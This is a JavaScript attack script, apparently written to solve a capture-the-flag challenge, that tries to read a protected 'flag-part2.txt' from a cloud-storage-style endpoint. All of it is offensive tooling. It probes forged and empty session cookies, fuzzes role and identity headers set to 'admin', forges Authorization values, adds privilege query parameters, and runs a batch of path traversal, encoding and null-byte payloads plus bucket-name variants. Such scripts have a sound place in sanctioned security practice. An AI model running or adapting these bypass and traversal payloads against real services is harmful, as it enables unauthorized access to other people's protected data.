import { req } from './cli.mjs';

const B = '/cos/blog-assets-1250000000/flag-part2.txt';
const sid = (await req('/api/login', { method: 'POST', body: { username: 'u6677', password: 'Passw0rd!' } })).headers['set-cookie']?.match(/sid=([0-9a-f]+)/)?.[1];
console.log('sid', sid);

async function g(path, opts = {}) {
  const r = await req(path, opts);
  const code = (r.text.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1];
  const msg = (r.text.match(/<Message>([^<]*)<\/Message>/) || [, ''])[1];
  return { s: r.status, code, msg, t: r.text.replace(/\s+/g, ' ').trim().slice(0, 90) };
}
function p(label, x) { console.log(String(x.s).padEnd(4), (x.code || '-').padEnd(14), '|', label.slice(0, 70).padEnd(72), '|', x.t.slice(0, 60)); }

console.log('\n=== A. no session at all ===');
p('no cookie', await g(B));
p('empty sid', await g(B, { headers: { Cookie: 'sid=' } }));
p('random sid', await g(B, { headers: { Cookie: 'sid=' + 'a'.repeat(32) } }));

console.log('\n=== B. header fuzz on COS endpoint (as guest) ===');
const hdrNames = ['X-Role', 'X-User-Role', 'Role', 'Admin', 'Is-Admin', 'X-Is-Admin', 'X-Admin', 'X-Username', 'X-User', 'Username',
  'X-Forwarded-User', 'X-Forwarded-Role', 'X-Authenticated-User', 'X-Auth-Request-User', 'X-Remote-User',
  'X-Original-User', 'X-User-Id', 'X-Account', 'X-Email', 'Authorization'];
for (const h of hdrNames) {
  const v = /role|admin/i.test(h) ? 'admin' : 'admin';
  p(h + ': ' + v, await g(B, { sid, headers: { [h]: v } }));
}
p('Authorization: Bearer admin', await g(B, { sid, headers: { Authorization: 'Bearer admin' } }));
p('Authorization: Basic YWRtaW46YWRtaW4=', await g(B, { sid, headers: { Authorization: 'Basic YWRtaW46YWRtaW4=' } }));

console.log('\n=== C. query params on COS endpoint ===');
for (const q of ['', '?admin=1', '?role=admin', '?is_admin=1', '?username=admin', '?user=admin', '?X-Role=admin',
  '?action=admin', '?token=admin', '?debug=1', '?internal=1', '?from=127.0.0.1', '?ip=127.0.0.1']) {
  p(q || '(none)', await g(B + q, { sid }));
}

console.log('\n=== D. path encoding / traversal ===');
const paths = [
  B + '/', B + '/.', B + '/..', './' + 'flag-part2.txt', 'sub/../flag-part2.txt',
  '%2e/flag-part2.txt', '%2e%2e/flag-part2.txt', '..%2Fflag-part2.txt',
  'flag-part2.txt%2F..%2Fflag-part2.txt', 'flag-part2.txt%252F..%252Fflag-part2.txt',
  '%2E%2E%2F%2E%2E%2Fflag-part2.txt', '....//flag-part2.txt', '..;/flag-part2.txt',
  'flag-part2.txt;', 'flag-part2.txt.', ' flag-part2.txt', 'flag-part2.txt ',
  'FLAG-part2.txt', 'Flag-part2.txt',
  '/flag-part2.txt', '//flag-part2.txt',
  'flag-part2.txt%00', '%00flag-part2.txt',
  'flag-part2.txt%20', 'flag-part2.txt%09',
  '.%2fflag-part2.txt', '%2e%2fflag-part2.txt',
];
for (const s of paths) p(s, await g('/cos/blog-assets-1250000000/' + s, { sid }));

console.log('\n=== E. bucket variants ===');
for (const s of ['BLOG-ASSETS-1250000000', 'blog-assets-1250000000.', '.blog-assets-1250000000',
  'blog-assets-1250000000%00', 'blog%2dassets%2d1250000000', '%62log-assets-1250000000',
  'blog-assets-12500000001', 'blog-assets-1250000000x']) {
  p(s + '/flag-part2.txt', await g('/cos/' + s + '/flag-part2.txt', { sid }));
}
